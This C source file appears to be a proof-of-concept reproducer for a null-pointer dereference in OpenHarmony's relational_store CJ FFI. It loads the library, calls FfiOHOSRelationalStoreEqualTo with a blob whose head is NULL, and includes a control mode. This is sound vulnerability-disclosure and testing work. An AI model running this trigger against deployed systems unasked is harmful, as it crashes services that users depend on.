/* Malformed-input client for the relational_store CJ predicate ABI.
 *
 * Case: rdb_cj_blob_null_head (CWE-476)
 *
 * The defect is one loop in OH's own source:
 *   relational_store_utils.cpp:74-80
 *   NativeRdb::ValueObject ValueTypeToValueObjectBlob(const ValueType& value)
 *   {
 *       std::vector<uint8_t> blob;
 *       for (int64_t j = 0; j < value.Uint8Array.size; j++) {
 *           blob.push_back(value.Uint8Array.head[j]);   // head never checked
 *       }
 *       ...
 *   }
 *
 * Reachable from at least five CJ FFI entry points that take a caller-supplied
 * ValueType by value (FfiOHOSRelationalStoreEqualTo and friends), which hand it
 * straight to ValueTypeToValueObject.
 *
 * Usage: ./poc_rdb <lib.so> trigger|control
 *   control: head points at real bytes, size=4  -> converts normally
 *   trigger: head is NULL, size=4               -> null dereference in the loop
 *
 * The library is not built in this product; build it first (see build.sh) or
 * point the client at any build that exports FfiOHOSRelationalStoreEqualTo.
 */
#define _GNU_SOURCE
#include <dlfcn.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

/* CJ 的 CArrUI8：{ head, size } */
typedef struct {
    uint8_t *head;
    int64_t size;
} CArrUI8;

/* CJ 的 ValueType：首字段是类型标签，其后是联合体。这里只用到 blob 分支。 */
#define TYPE_BLOB 6

typedef struct {
    int32_t type;
    int32_t pad;
    union {
        int32_t i32;
        int64_t i64;
        double dou;
        char *string;
        bool boolean;
        CArrUI8 uint8Array;
        void *asset;
    } u;
} ValueType;

typedef int32_t (*predicate_eq_fn)(int64_t id, const char *field, ValueType value);

int main(int argc, char **argv)
{
    if (argc != 3 || (strcmp(argv[2], "trigger") && strcmp(argv[2], "control"))) {
        fprintf(stderr, "usage: %s <lib.so> trigger|control\n", argv[0]);
        return 2;
    }
    void *lib = dlopen(argv[1], RTLD_LAZY | RTLD_LOCAL);
    if (!lib) {
        fprintf(stderr, "load_error=%s\n", dlerror());
        return 3;
    }
    predicate_eq_fn eq = (predicate_eq_fn)dlsym(lib, "FfiOHOSRelationalStoreEqualTo");
    if (!eq) {
        fprintf(stderr, "missing FfiOHOSRelationalStoreEqualTo\n");
        return 4;
    }

    static uint8_t payload[4] = {0xDE, 0xAD, 0xBE, 0xEF};
    ValueType value;
    memset(&value, 0, sizeof(value));
    value.type = TYPE_BLOB;
    value.u.uint8Array.size = 4;
    value.u.uint8Array.head = strcmp(argv[2], "trigger") ? payload : NULL;

    printf("case=rdb_blob_%s head=%p size=%lld\n", argv[2],
           (void *)value.u.uint8Array.head, (long long)value.u.uint8Array.size);
    fflush(stdout);

    int32_t ret = eq(1, "id", value);
    printf("case=rdb_blob_%s returned %d\n", argv[2], ret);
    return 0;
}
